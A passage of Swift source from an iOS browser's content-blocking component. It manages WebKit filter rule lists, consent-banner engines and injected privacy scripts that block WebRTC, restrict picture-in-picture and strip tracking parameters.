            // WKPreferences is shared with the live page, so this takes effect without recreating the web view.
            tab.webViewConfiguration.preferences.javaScriptCanOpenWindowsAutomatically = !blockPopups
        }

        // WebRTC / media scripts run at document start, so loaded pages need a reload to pick up the change.
        if reloadAfterNextApply {
            reloadAfterNextApply = false
            // Sleeping tabs have no web view; they load with the new scripts when woken.
            for tab in tabs {
                if let webView = tab.liveWebView, webView.url != nil { webView.reload() }
            }
        }
    }

    /// Synchronously attaches the current rules/scripts to a tab if it hasn't been configured yet.
    func configure(_ tab: BrowserTab, userscripts: [WKUserScript]) {
        // An extension's own pages (options, ...) get no rules or userscripts, like its popup: they can call the
        // extension's privileged APIs.
        guard tab.extensionPageHost == nil else {
            tab.contentBlocker = self
            return
        }
        let controller = tab.webViewConfiguration.userContentController
        let key = ObjectIdentifier(controller)
        lastUserscripts = userscripts
        tab.contentBlocker = self
        SiteContentBlocking.shared.register(tab)
        liveControllers.add(controller)
        if tab.isPrivate { privateControllers.insert(key) } else { privateControllers.remove(key) }
        guard !configuredControllers.contains(key) else { return }
        // Scriptlets for the page the tab shows (or is about to load), so they're in place for its first document.
        updateScriptletEntry(forHost: tab.currentPageHost, isPrivate: tab.isPrivate, key: key)
        applyCurrentRules(to: controller, userscripts: userscripts)
        // Per-site switch: a page on a site with blocking off keeps running without the rule lists.
        if !SiteContentBlocking.shared.isBlockingEnabled(forHost: tab.currentPageHost, isPrivate: tab.isPrivate) {
            setRuleListsEnabled(false, on: controller)
        }
        configuredControllers.insert(key)
    }

    // MARK: Rule lists

    /// The lists the current settings call for.
    private var requiredLists: [FilterRuleList] {
        guard ubolEnabled else { return [] }
        var lists: [FilterRuleList] = [.ads, .trackers]
        if ubolMode != .basic { lists.append(.cosmetic) }
        if blockAnnoyances { lists.append(.annoyances) }
        return lists
    }

    /// The required lists that are ready to attach.
    private var activeRuleLists: [WKContentRuleList] {
        requiredLists.compactMap { compiledLists[$0] }
    }

    /// Everything a controller gets while blocking is on for its site: the bundled lists (when the blocker is on)
    /// followed by the user's custom list (which has its own on/off switches in Custom Blocklists).
    private var attachableRuleLists: [WKContentRuleList] {
        (ubolEnabled ? activeRuleLists : []) + [customBlocklists.ruleList].compactMap { $0 }
            + enabledSupplementalLists.compactMap { supplementalLists[$0] }
    }

    // MARK: Supplemental lists (third-party fonts, ping / beacons)

    /// The single-rule lists switched on in Settings (independent of the bundled filter lists' switch).
    private var enabledSupplementalLists: [SupplementalRuleList] {
        var lists: [SupplementalRuleList] = []
        if blockThirdPartyFonts { lists.append(.thirdPartyFonts) }
        if blockPingBeacons { lists.append(.pingBeacons) }
        return lists
    }

    /// A fonts / ping switch changed: every controller re-attaches its lists on the next apply pass (a switched-on
    /// list that isn't compiled yet attaches itself as soon as it is, see `startLoadingSupplementalLists`).
    private func supplementalSettingDidChange() {
        startLoadingSupplementalLists()
        configuredControllers.removeAll()
        onSettingsChanged?()
    }

    /// Loads (store lookup, or compile on a miss) every enabled supplemental list that isn't loaded or loading yet.
    func startLoadingSupplementalLists() {
        for list in enabledSupplementalLists where supplementalLists[list] == nil && supplementalTasks[list] == nil {
            supplementalTasks[list] = Task { @MainActor [weak self] in
                let ruleList: WKContentRuleList?
                if let cached = await Self.lookupRuleList(identifier: list.identifier) {
                    ruleList = cached
                } else {
                    ruleList = await Self.compileRuleListOnce(identifier: list.identifier, json: list.json, logFailure: true)
                }
                guard let self else { return }
                guard let ruleList else {
                    // Logged by `compileRuleListOnce`; a later switch flip retries.
                    self.supplementalTasks[list] = nil
                    return
                }
                self.supplementalLists[list] = ruleList
                guard self.enabledSupplementalLists.contains(list) else { return }
                for controller in self.liveControllers.allObjects
                where self.configuredControllers.contains(ObjectIdentifier(controller))
                    && !self.rulesDisabledControllers.contains(ObjectIdentifier(controller)) {
                    controller.add(ruleList)
                }
            }
        }
    }

    // MARK: Data Saver

    /// Loads the Data Saver list (store lookup, or a compile of a few milliseconds on a miss) and attaches it to every
    /// configured controller as soon as it's ready.
    func startLoadingDataSaverList() {
        guard dataSaverList == nil, dataSaverTask == nil else { return }
        dataSaverTask = Task { @MainActor [weak self] in
            let ruleList: WKContentRuleList?
            if let cached = await Self.lookupRuleList(identifier: Self.dataSaverIdentifier) {
                ruleList = cached
            } else {
                ruleList = await Self.compileRuleListOnce(
                    identifier: Self.dataSaverIdentifier, json: Self.dataSaverRuleJSON, logFailure: true
                )
            }
            guard let self else { return }
            self.dataSaverTask = nil
            guard let ruleList else { return }
            self.dataSaverList = ruleList
            guard self.dataSaverEnabled else { return }
            for controller in self.liveControllers.allObjects
            where self.configuredControllers.contains(ObjectIdentifier(controller)) {
                controller.add(ruleList)
            }
        }
    }

    /// Attaches the Data Saver list when it's on (also on controllers whose site has the blocker switched off).
    private func attachDataSaver(to controller: WKUserContentController) {
        if dataSaverEnabled, let dataSaverList { controller.add(dataSaverList) }
    }

    // MARK: Live rule count

    /// WebKit rules currently in force for a site with blocking on: the bundled lists the current mode needs
    /// (counts from `rules_manifest.json`), the compiled custom list, and one rule each for the fonts / ping switches.
    /// Pure arithmetic on cached values: nothing is read from disk or recompiled.
    /// A list that failed to load or compile is attached nowhere, so it isn't counted.
    var activeRuleCount: Int {
        let bundled = requiredLists.filter { !failedLists.contains($0) }.reduce(0) { $0 + $1.ruleCount }
        let custom = customBlocklists.ruleList == nil ? 0 : customBlocklists.status.ruleCount
        return bundled + custom + (blockThirdPartyFonts ? 1 : 0) + (blockPingBeacons ? 1 : 0)
    }

    /// e.g. "Filters updated Dec 8, 2026": the newer of the bundled lists' build date and the last successful update
    /// of an enabled subscribed list.
    var lastUpdatedSummary: String {
        var latest = ubolEnabled ? FilterRuleList.bundledListsDate : nil
        if customBlocklists.ruleList != nil {
            for subscription in customBlocklists.subscriptions where subscription.isEnabled {
                if let updated = subscription.lastUpdated, updated > (latest ?? .distantPast) { latest = updated }
            }
        }
        guard let latest else { return String(localized: "Filters not yet updated") }
        return String(localized: "Filters updated \(Self.summaryDateFormatter.string(from: latest))")
    }

    /// "1,234 rules active" (localized grouping).
    var activeRuleCountSummary: String {
        let count = activeRuleCount
        let number = NumberFormatter.localizedString(from: NSNumber(value: count), number: .decimal)
        return count == 1 ? String(localized: "1 rule active") : String(localized: "\(number) rules active")
    }

    private static let summaryDateFormatter: DateFormatter = {
        let formatter = DateFormatter()
        formatter.dateStyle = .medium
        formatter.timeStyle = .none
        return formatter
    }()

    /// The custom list was (re)compiled or turned off: swap it on every configured controller whose site has blocking
    /// on. Controllers with the per-site switch off pick it up when it's turned back on (`setRuleListsEnabled`).
    private func customRuleListDidChange(old: WKContentRuleList?, new: WKContentRuleList?) {
        for controller in liveControllers.allObjects
        where configuredControllers.contains(ObjectIdentifier(controller))
            && !rulesDisabledControllers.contains(ObjectIdentifier(controller)) {
            if let old { controller.remove(old) }
            if let new { controller.add(new) }
        }
    }

    /// True while a required list is still loading or compiling.
    var isWaitingForRuleLists: Bool {
        requiredLists.contains { compiledLists[$0] == nil && !failedLists.contains($0) }
    }

    /// True while the network lists (ads, trackers) are still loading. These decide what a page may request, so a
    /// page loaded before them is reloaded once they attach; cosmetic / annoyance lists apply from the next load.
    private var isWaitingForNetworkLists: Bool {
        [FilterRuleList.ads, .trackers].contains {
            requiredLists.contains($0) && compiledLists[$0] == nil && !failedLists.contains($0)
        }
    }

    /// Starts loading every required list that isn't loaded or loading yet. Store lookups and JSON reads run
    /// concurrently off the main thread; compiles are queued in `FilterRuleList` order (WebKit's store compiles
    /// one list at a time anyway), so the ad list is ready first.
    func startLoadingRuleLists() {
        for list in requiredLists where compiledLists[list] == nil && listTasks[list] == nil && !failedLists.contains(list) {
            let previous = lastListTask
            let identifier = list.identifier
            let resourceName = list.resourceName
            let task = Task { @MainActor [weak self] () -> WKContentRuleList? in
                let ruleList = await Self.loadOrCompileRuleList(
                    identifier: identifier, resourceName: resourceName, after: previous
                )
                self?.ruleListDidLoad(list, ruleList)
                return ruleList
            }
            listTasks[list] = task
            lastListTask = task
        }
    }

    /// A list finished loading: attach it to every live controller that should have it, and once the network lists
    /// are in, reload the tabs that loaded a page before them (first launch only, at most once per tab).
    private func ruleListDidLoad(_ list: FilterRuleList, _ ruleList: WKContentRuleList?) {
        listTasks.removeValue(forKey: list)
        guard let ruleList else {
            failedLists.insert(list)
            Self.logger.error("Filter list \(list.rawValue, privacy: .public) is unavailable")
            DiagnosticsManager.shared.recordError("Filter list \(list.rawValue) is unavailable", category: "ContentBlocker")
            return
        }
        compiledLists[list] = ruleList
        if requiredLists.contains(list) {
            for controller in liveControllers.allObjects
            where configuredControllers.contains(ObjectIdentifier(controller))
                && !rulesDisabledControllers.contains(ObjectIdentifier(controller)) {
                controller.add(ruleList)
            }
        }
        guard !isWaitingForNetworkLists else { return }
        reloadUnfilteredTabs()
        guard !isWaitingForRuleLists else { return }
        Self.logger.info("Filter lists ready: \(self.requiredLists.map(\.rawValue).joined(separator: ", "), privacy: .public) (\(Int(Date().timeIntervalSince(self.createdAt) * 1000)) ms after launch)")
        DiagnosticsManager.shared.record(
            "Filter lists ready: \(requiredLists.map(\.rawValue).joined(separator: ", ")) (\(Int(Date().timeIntervalSince(createdAt) * 1000)) ms after launch)",
            category: "ContentBlocker"
        )
        #if DEBUG || PRISIM_BENCH
        PerfBench.mark("filter-lists-ready")
        #endif
        removeStaleRuleListsIfNeeded()
    }

    private func reloadUnfilteredTabs() {
        let tabs = unfilteredTabs.allObjects
        unfilteredTabs.removeAllObjects()
        if !tabs.isEmpty {
            Self.logger.info("Reloading \(tabs.count) tab(s) that loaded before the filter lists were ready")
        }
        for tab in tabs where tab.isContentBlockingActive {
            if let webView = tab.liveWebView, webView.url != nil {
                tab.resetBlockedResources()
                webView.reload()
            }
        }
    }

    /// Called before every main-frame navigation (`BrowserTab.applySiteContentBlocking`): remembers tabs whose page
    /// loads before the network lists are attached.
    func noteMainFrameLoad(in tab: BrowserTab, blockingEnabled: Bool) {
        if blockingEnabled && isWaitingForNetworkLists {
            unfilteredTabs.add(tab)
        }
    }

    /// Frees the disk space of lists from earlier builds (including the old single `ubol` list and every
    /// `com.alzaden.prisim.rules.<list>.<hash>` whose hash no longer matches `rules_manifest.json`). Runs once at
    /// launch: the current identifiers are fixed by the bundle, so anything else under the prefix is stale. Lists
    /// that are merely switched off (e.g. annoyances) keep their current identifier and so stay cached.
    private func removeStaleRuleListsIfNeeded() {
        guard !didRemoveStaleLists else { return }
        didRemoveStaleLists = true
        let current = Set(
            FilterRuleList.allCases.map(\.identifier) + SupplementalRuleList.allCases.map(\.identifier)
                + [CustomBlocklistManager.identifier, Self.dataSaverIdentifier]
        )
        let store = WKContentRuleListStore.default()
        store?.getAvailableContentRuleListIdentifiers { identifiers in
            let stale = (identifiers ?? []).filter { $0.hasPrefix(Self.storeIdentifierPrefix) && !current.contains($0) }
            for identifier in stale {
                store?.removeContentRuleList(forIdentifier: identifier) { error in
                    if let error {
                        Self.logger.error("Failed to remove stale rule list \(identifier, privacy: .public): \(error.localizedDescription, privacy: .public)")
                    }
                }
                Self.logger.info("Removed stale rule list \(identifier, privacy: .public)")
            }
            if !stale.isEmpty {
                DiagnosticsManager.shared.record("Removed \(stale.count) stale rule list(s)", category: "ContentBlocker")
            }
        }
    }

    // MARK: Scriptlets

    /// The scriptlet source for `host`, or nil when nothing should run there (blocker off, Basic mode, site
    /// exception, or simply no rules for the site: those pages get no extra script at all).
    private func scriptletSource(forHost host: String?, isPrivate: Bool) -> String? {
        guard ubolEnabled, ubolMode != .basic, let host, !host.isEmpty,
              SiteContentBlocking.shared.isBlockingEnabled(forHost: host, isPrivate: isPrivate) else { return nil }
        return scriptletEngine.source(forHost: host, includeAnnoyances: blockAnnoyances)
    }

    /// Updates the stored scriptlet script for a controller; returns true when it changed.
    @discardableResult
    private func updateScriptletEntry(forHost host: String?, isPrivate: Bool, key: ObjectIdentifier) -> Bool {
        let source = scriptletSource(forHost: host, isPrivate: isPrivate)
        guard source != scriptletScripts[key]?.source else { return false }
        if let source {
            let script = WKUserScript(source: source, injectionTime: .atDocumentStart, forMainFrameOnly: false, in: .page)
            scriptletScripts[key] = (source, script)
        } else {
            scriptletScripts[key] = nil
        }
        return true
    }

    /// Per-site scriptlets: attaches the site's scriptlet script before a main-frame navigation (called with the
    /// per-site rule-list switch, see `BrowserTab.applySiteContentBlocking`), and takes it off for other sites.
    func setScriptlets(forHost host: String?, isPrivate: Bool, on controller: WKUserContentController) {
        let key = ObjectIdentifier(controller)
        let hadScript = scriptletScripts[key] != nil
        guard updateScriptletEntry(forHost: host, isPrivate: isPrivate, key: key) else { return }
        if !hadScript, let entry = scriptletScripts[key] {
            controller.addUserScript(entry.script)
            return
        }
        // A user script can't be removed or replaced on its own: re-attach everything, keeping the rule-list switch.
        let wasRulesDisabled = rulesDisabledControllers.contains(key)
        applyCurrentRules(to: controller, userscripts: lastUserscripts)
        if wasRulesDisabled { setRuleListsEnabled(false, on: controller) }
    }

    func applyCurrentRules(to controller: WKUserContentController, userscripts: [WKUserScript] = []) {
        controller.removeAllContentRuleLists()
        controller.removeAllUserScripts()
        // iOS 15 only: missing modern built-ins (structuredClone, Array methods, …). Never added on iOS 16+.
        if #unavailable(iOS 16.0) {
            controller.addUserScript(LegacyWebKitPolyfills.userScript)
        }
        // Tiered polyfills (< 16.4, < 17.0, < 17.4) + CSS compat bridge (< 17.5), nothing at all on iOS 17.5+, and JS
        // error capture while Diagnostics is on.
        WebCompatibility.install(on: controller)

        controller.removeScriptMessageHandler(forName: AutoconsentFrames.handlerName, contentWorld: AutoconsentFrames.world)
        controller.removeScriptMessageHandler(forName: ConsentProbe.handlerName, contentWorld: .defaultClient)
        if hasConsentEngine {
            // 2-stage lazy loader: only the ~1.5 KB probe runs on every page; the 480-520 KB consent engine is
            // evaluated (`consentProbeDidFire`) only once the probe actually sees a consent banner / CMP.
            controller.addUserScript(ConsentProbe.userScript)
            controller.add(consentProbeHandler, contentWorld: .defaultClient, name: ConsentProbe.handlerName)
            controller.addUserScript(autoconsentFrameStubScript)
            controller.add(autoconsentFrameHandler, contentWorld: AutoconsentFrames.world, name: AutoconsentFrames.handlerName)
            preloadConsentEngine()
        }
        // Before any page script: these only matter if they run first.
        if antiAdblockControllers.contains(ObjectIdentifier(controller)) {
            controller.addUserScript(antiAdblockUserScript)
        }
        if ubolEnabled, let scriptlets = scriptletScripts[ObjectIdentifier(controller)] {
            controller.addUserScript(scriptlets.script)
        }
        if InputAutoZoom.isEnabled {
            controller.addUserScript(inputAutoZoomUserScript)
        }
        if backgroundPlayback {
            controller.addUserScript(backgroundPlaybackUserScript)
        }
        if UIDevice.current.userInterfaceIdiom == .phone {
            controller.addUserScript(desktopViewportUserScript)
        }
        if BrowsingPrefs.isIPhoneDuo {
            controller.addUserScript(duoViewportCoverUserScript)
        }

        rulesDisabledControllers.remove(ObjectIdentifier(controller))
        BlockedResourceReport.installHandler(on: controller)
        attachableRuleLists.forEach { controller.add($0) }
        attachDataSaver(to: controller)
        if ubolEnabled {
            controller.addUserScript(BlockedResourceReport.userScript)
            controller.addUserScript(BlockedResourceReport.networkHookScript)
            if ubolMode != .basic {
                controller.addUserScript(privacyUserScript)
            }
        }
        if antiFingerprintingEnabled {
            controller.addUserScript(fingerprintUserScript())
        }
        if blockWebRTC {
            controller.addUserScript(webRTCUserScript)
        }
        if strictMediaPrivacy {
            controller.addUserScript(mediaPrivacyUserScript)
        }
        for script in userscripts {
            controller.addUserScript(script)
        }
        // Website Dark Mode (Dark Reader, only when some page would get the dark look), translation bridge, and geolocation pre-prompt.
        let isPrivate = privateControllers.contains(ObjectIdentifier(controller))
        if let darkMode = WebsiteDarkMode.shared.userScript(isPrivate: isPrivate) {
            controller.addUserScript(darkMode)
        }
        // Private tabs with AI disabled never get the translation bridge script; regular and allowed Private tabs do.
        if !AIPrivacyGate.blocksAI(isPrivate: isPrivate) {
            controller.addUserScript(PageTranslationBridge.userScript)
            // Spark's cross-origin subframe reporter (`.defaultClient`, never the page world).
            controller.addUserScript(AgentFrameBridge.userScript)
        }
        GeolocationPrePrompt.install(on: controller)
    }

    /// Diagnostics logging was switched on/off: tabs re-attach their scripts (with or without JS error capture).
    func diagnosticsSettingDidChange() {
        configuredControllers.removeAll()
        onSettingsChanged?()
    }

    /// "Allow AI in Private Tabs" changed: Private tabs gain or lose the translation bridge script. Re-attach
    /// scripts first, then reload open Private tabs so their current documents match the new gate.
    func privateAIGateDidChange(tabs: [BrowserTab]) async {
        guard tabs.contains(where: \.isPrivate) else { return }
        invalidateAll()
        await prepareAndApply(to: tabs, userscripts: lastUserscripts)
        for tab in tabs where tab.isPrivate {
            if let webView = tab.liveWebView, webView.url != nil { webView.reload() }
        }
    }

    /// The per-site exceptions (`SiteContentBlocking.disabledSites`) changed. Their list is baked into the autoconsent
    /// main-frame script, so every content controller needs its scripts re-attached: `reloading` tabs (about to
    /// reload) right away, the rest on the next apply pass.
    func siteExceptionsDidChange(reloading tabs: [BrowserTab]) {
        guard hasConsentEngine else { return }
        configuredControllers.removeAll()
        let userscripts = lastUserscripts
        for tab in tabs { configure(tab, userscripts: userscripts) }
        preloadConsentEngine()
        onSettingsChanged?()
    }

    /// Called by `AutoconsentFrames.Handler` when a frame from a consent-manager host asks for the consent
    /// bundle: evaluates the selected engine in that frame (autoconsent in `.page`, Consent-O-Matic in its own world).
    func injectAutoconsent(into frame: WKFrameInfo, of webView: WKWebView) {
        guard !frame.isMainFrame,
              SiteContentBlocking.shared.isBlockingEnabled(
                  forHost: webView.url?.host, isPrivate: BrowserTabRegistry.tab(for: webView)?.isPrivate ?? false
              ),
              hasConsentEngine else { return }
        Task { @MainActor [weak self, weak webView] in
            guard let self, let webView, let consent = await self.activeConsentEngine() else { return }
            webView.evaluateJavaScript(consent.source, in: frame, in: consent.world, completionHandler: nil)
        }
    }

    /// Stage 2 of the lazy consent loader: the main-frame probe (`ConsentProbe`) saw a consent banner / CMP
    /// (`reason`), or asks whether a CMP global exists (`reason == "globals?"`, checked here in the `.page` world,
    /// which the isolated probe can't see). Evaluates the selected engine once per document, in its world.
    func consentProbeDidFire(reason: String, frame: WKFrameInfo, webView: WKWebView) {
        guard frame.isMainFrame,
              SiteContentBlocking.shared.isBlockingEnabled(
                  forHost: webView.url?.host, isPrivate: BrowserTabRegistry.tab(for: webView)?.isPrivate ?? false
              ),
              hasConsentEngine else { return }
        if reason == "globals?" {
            webView.evaluateJavaScript(ConsentProbe.globalsCheck, in: nil, in: .page) { [weak self, weak webView] result in
                guard case .success(let value) = result, let found = value as? String, !found.isEmpty,
                      let self, let webView else { return }
                self.injectConsentEngine(reason: "global " + found, into: webView)
            }
            return
        }
        injectConsentEngine(reason: reason, into: webView)
    }

    private func injectConsentEngine(reason: String, into webView: WKWebView) {
        Task { @MainActor [weak self, weak webView] in
            guard let self, let webView, let consent = await self.activeConsentEngine() else { return }
            // Marks the document in the probe's world first, so the probe stops and nothing is evaluated twice.
            webView.evaluateJavaScript(ConsentProbe.markDone, in: nil, in: .defaultClient) { [weak self, weak webView] result in
                guard let self, let webView, case .success(let value) = result, value as? Bool == true else { return }
                let started = Date()
                webView.evaluateJavaScript(consent.source, in: nil, in: consent.world) { _ in
                    let ms = Int(Date().timeIntervalSince(started) * 1000)
                    Self.logger.info("Consent banner detected (\(reason, privacy: .public)): loaded \(self.cookieBannerMode.rawValue, privacy: .public) in \(ms) ms")
                    DiagnosticsManager.shared.record("Consent banner detected: loaded \(self.cookieBannerMode.rawValue) engine", category: "ContentBlocker")
                }
            }
        }
    }

    /// Per-site Anti-Anti-Adblock: attaches the anti-adblock-wall script to a tab's content controller while it shows
    /// a site that has it on, and takes it off again for every other site. User scripts apply to documents created
    /// after the change, so `BrowserTab` calls this before each main-frame navigation (and before a reload).
    func setAntiAdblockEnabled(_ enabled: Bool, on controller: WKUserContentController) {
        let key = ObjectIdentifier(controller)
        guard enabled != antiAdblockControllers.contains(key) else { return }
        if enabled {
            antiAdblockControllers.insert(key)
            controller.addUserScript(antiAdblockUserScript)
        } else {
            antiAdblockControllers.remove(key)
            // A single user script can't be removed: re-attach everything without it. The per-site rule-list switch
            // is kept as it was.
            let wasRulesDisabled = rulesDisabledControllers.contains(key)
            applyCurrentRules(to: controller, userscripts: lastUserscripts)
            if wasRulesDisabled { setRuleListsEnabled(false, on: controller) }
        }
    }

    /// Per-site Ad & Tracker Blocker switch (`SiteContentBlocking`): detaches the filter rule list from a tab's
    /// content controller while it shows a site with blocking off, and re-attaches it afterwards. Rule lists apply
    /// to loads that start after the change, so callers do this before the main-frame request (or reload).
    func setRuleListsEnabled(_ enabled: Bool, on controller: WKUserContentController) {
        let key = ObjectIdentifier(controller)
        let currentlyDisabled = rulesDisabledControllers.contains(key)
        if enabled {
            guard currentlyDisabled else { return }
            rulesDisabledControllers.remove(key)
            attachableRuleLists.forEach { controller.add($0) }
        } else {
            guard !currentlyDisabled else { return }
            rulesDisabledControllers.insert(key)
            controller.removeAllContentRuleLists()
            // Data Saver isn't part of the Ad & Tracker Blocker: it stays on for this site.
            attachDataSaver(to: controller)
        }
    }

    /// Store lookup first (the compiled list is cached under its versioned identifier); on a miss, reads the JSON
    /// off the main thread (concurrently with the other lists) and compiles it once `previous` is done.
    private static func loadOrCompileRuleList(
        identifier: String,
        resourceName: String,
        after previous: Task<WKContentRuleList?, Never>?
    ) async -> WKContentRuleList? {
        let started = Date()
        if let cached = await lookupRuleList(identifier: identifier) {
            logger.info("Loaded \(identifier, privacy: .public) from cache in \(Int(Date().timeIntervalSince(started) * 1000)) ms")
            DiagnosticsManager.shared.record("Loaded \(identifier) from cache", category: "ContentBlocker")
            return cached
        }
        let json: String? = await Task.detached(priority: .userInitiated) { () -> String? in
            guard let url = Bundle.main.url(forResource: resourceName, withExtension: "json") else { return nil }
            return try? String(contentsOf: url, encoding: .utf8)
        }.value
        guard let json else {
            logger.error("Missing bundled resource: \(resourceName, privacy: .public).json")
            DiagnosticsManager.shared.recordError("Missing bundled resource: \(resourceName).json", category: "ContentBlocker")
            return nil
        }
        let jsonReady = Date()
        _ = await previous?.value
        let compileStart = Date()
        let list = await compileRuleList(identifier: identifier, json: json)
        if list != nil {
            logger.info("Compiled \(identifier, privacy: .public) in \(Int(Date().timeIntervalSince(compileStart) * 1000)) ms (0 errors; JSON ready \(Int(jsonReady.timeIntervalSince(started) * 1000)) ms, queued \(Int(compileStart.timeIntervalSince(jsonReady) * 1000)) ms)")
            DiagnosticsManager.shared.record(
                "Compiled \(identifier) in \(Int(Date().timeIntervalSince(compileStart) * 1000)) ms", category: "ContentBlocker"
            )
        }
        return list
    }

    private static func lookupRuleList(identifier: String) async -> WKContentRuleList? {
        await withCheckedContinuation { continuation in
            WKContentRuleListStore.default().lookUpContentRuleList(forIdentifier: identifier) { ruleList, _ in
                continuation.resume(returning: ruleList)
            }
        }
    }

    private static func compileRuleList(identifier: String, json: String) async -> WKContentRuleList? {
        let hasWebSocketType = json.contains("\"websocket\"")
        if let list = await compileRuleListOnce(identifier: identifier, json: json, logFailure: !hasWebSocketType) {
            return list
        }
        // Older WebKit (iOS 15.x) doesn't know the `websocket` resource type and rejects the whole list; there `raw`
        // already covers WebSocket loads, so retry with the type folded into it.
        guard hasWebSocketType else { return nil }
        let legacy = json.replacingOccurrences(of: "\"websocket\"", with: "\"raw\"")
        logger.info("Retrying \(identifier, privacy: .public) with websocket folded into raw")
        return await compileRuleListOnce(identifier: identifier, json: legacy, logFailure: true)
    }

    private static func compileRuleListOnce(identifier: String, json: String, logFailure: Bool) async -> WKContentRuleList? {
        await withCheckedContinuation { continuation in
            WKContentRuleListStore.default().compileContentRuleList(
                forIdentifier: identifier,
                encodedContentRuleList: json
            ) { ruleList, error in
                if let error, logFailure {
                    logger.error("Failed to compile \(identifier, privacy: .public): \(error.localizedDescription, privacy: .public)")
                    DiagnosticsManager.shared.recordError(
                        "Failed to compile \(identifier): \(error.localizedDescription)", category: "ContentBlocker"
                    )
                }
                continuation.resume(returning: ruleList)
            }
        }
    }

    /// WebRTC IP-leak protection: peer connections and data channels throw `NotSupportedError` on construction,
    /// so no STUN/ICE candidates (local or public IPs) are ever gathered. `navigator.mediaDevices` is left intact.
    private static let blockWebRTCScript: String = #"""
    (function() {
        const names = ['RTCPeerConnection', 'webkitRTCPeerConnection', 'mozRTCPeerConnection', 'RTCDataChannel'];
        function stubWindow(win) {
            if (!win) return;
            for (const name of names) {
                try {
                    const original = win[name];
                    if (typeof original === 'undefined' || original.__prisimStub) continue;
                    const stub = function() {
                        throw new win.DOMException('WebRTC is disabled', 'NotSupportedError');
                    };
                    if (original && original.prototype) {
                        stub.prototype = original.prototype;
                    }
                    try { Object.defineProperty(stub, '__prisimStub', { value: true }); } catch (e) {}
                    Object.defineProperty(stub, 'name', { value: name });
                    Object.defineProperty(stub, 'toString', {
                        value: function() { return 'function ' + name + '() { [native code] }'; }
                    });
                    // Non-configurable so page scripts can't restore the original constructor.
                    Object.defineProperty(win, name, { value: stub, writable: false, configurable: false, enumerable: false });
                } catch (e) {}
            }
        }
        stubWindow(window);
        // Synchronous about:blank iframes can expose an unpatched contentWindow before document_start runs.
        try {
            if (typeof HTMLIFrameElement !== 'undefined') {
                const cwDesc = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'contentWindow');
                if (cwDesc && typeof cwDesc.get === 'function') {
                    Object.defineProperty(HTMLIFrameElement.prototype, 'contentWindow', {
                        configurable: true,
                        enumerable: cwDesc.enumerable,
                        get: function() {
                            const w = cwDesc.get.call(this);
                            try { if (w) stubWindow(w); } catch (e) {}
                            return w;
                        }
                    });
                }
                const cdDesc = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'contentDocument');
                if (cdDesc && typeof cdDesc.get === 'function') {
                    Object.defineProperty(HTMLIFrameElement.prototype, 'contentDocument', {
                        configurable: true,
                        enumerable: cdDesc.enumerable,
                        get: function() {
                            const d = cdDesc.get.call(this);
                            try { if (d && d.defaultView) stubWindow(d.defaultView); } catch (e) {}
                            return d;
                        }
                    });
                }
            }
        } catch (e) {}
    })();
    """#

    /// Page-level Picture-in-Picture / AirPlay restriction. Complements the configuration flags, which WebKit
    /// only reads when a web view is created, so tabs opened before the toggle changed are covered too.
    private static let strictMediaPrivacyScript: String = #"""
    (function() {
        try {
            if (typeof HTMLVideoElement !== 'undefined') {
                const vp = HTMLVideoElement.prototype;
                const unsupported = () => Promise.reject(new DOMException('Picture-in-Picture is disabled.', 'NotSupportedError'));
                vp.requestPictureInPicture = unsupported;
                if (typeof vp.webkitSupportsPresentationMode === 'function') {
                    const origSupports = vp.webkitSupportsPresentationMode;
                    vp.webkitSupportsPresentationMode = function(mode) {
                        return mode === 'picture-in-picture' ? false : origSupports.apply(this, arguments);
                    };
                }
                if (typeof vp.webkitSetPresentationMode === 'function') {
                    const origSet = vp.webkitSetPresentationMode;
                    vp.webkitSetPresentationMode = function(mode) {
                        if (mode === 'picture-in-picture') return;
                        return origSet.apply(this, arguments);
                    };
                }
            }
            if (typeof HTMLMediaElement !== 'undefined') {
                HTMLMediaElement.prototype.webkitShowPlaybackTargetPicker = function() {};
            }
            try {
                Object.defineProperty(Document.prototype, 'pictureInPictureEnabled', { get: () => false, configurable: true });
            } catch (e) {}
            try { delete window.WebKitPlaybackTargetAvailabilityEvent; } catch (e) {}

            const harden = (el) => {
                try {
                    el.setAttribute('x-webkit-airplay', 'deny');
                    if (el.tagName === 'VIDEO') {
                        el.disablePictureInPicture = true;
                        el.setAttribute('disablepictureinpicture', '');
                    }
                    el.disableRemotePlayback = true;
                } catch (e) {}
            };
            const scan = (root) => {
                if (!root || !root.querySelectorAll) return;
                if (root.tagName === 'VIDEO' || root.tagName === 'AUDIO') harden(root);
                root.querySelectorAll('video, audio').forEach(harden);
            };
            new MutationObserver((records) => {
                for (const r of records) r.addedNodes.forEach(scan);
            }).observe(document, { childList: true, subtree: true });
            scan(document);
        } catch (e) {}
    })();
    """#

    /// Ad & Tracker Blocker runtime privacy protections: tracking query parameter stripping and 3rd-party beacon blocking.
    /// Deliberately adds no `navigator.doNotTrack` / `globalPrivacyControl` values and no global ad stubs
    /// (`adsbygoogle`, `googletag`, `ga`, ...): Safari exposes none of them, so they would make Prisim stand out.
    private static let ubolPrivacyScript: String = {
        // Single source of truth: the same `NavigationPrivacy.trackingParameters` set Swift strips from
        // top-level navigations, so the page-side script can never drift from it.
        let trackingParams = NavigationPrivacy.trackingParameters
            .map { "'" + $0.replacingOccurrences(of: "'", with: "\\'") + "'" }
            .sorted()
            .joined(separator: ", ")
        return #"""
    (function() {
        try {
            if (window === window.top && window.location.search) {
                const trackingParams = new Set([\#(trackingParams)]);
                const url = new URL(window.location.href);
                let changed = false;
                for (const key of Array.from(url.searchParams.keys())) {
                    if (trackingParams.has(key.toLowerCase())) {
                        url.searchParams.delete(key);
                        changed = true;
                    }
                }
                if (changed) {
                    window.history.replaceState(window.history.state, '', url.toString());
                }
            }
        } catch (e) {}

        try {
            const origBeacon = navigator.sendBeacon;
            if (typeof origBeacon === 'function') {
                navigator.sendBeacon = function(url, data) {
                    try {
                        const target = new URL(url, window.location.href);
                        if (target.hostname !== window.location.hostname) {
                            return true;
                        }
                    } catch (e) {}
                    return origBeacon.apply(this, arguments);
                };
            }
        } catch (e) {}
    })();
    """#
    }()

    /// The bundled DuckDuckGo autoconsent build (Z-Browser's `autoconsent-entry.js`). It constructs and
    /// initialises AutoConsent itself (`autoAction: 'optOut'`, `isMainWorld: true`, heuristic detection on) and
    /// sends no messages anywhere, so nothing leaves the device.
    /// The raw bundle; `activeConsentEngine()` wraps it with the current per-site exceptions.
    nonisolated private static func loadAutoconsentBundle() -> String? {
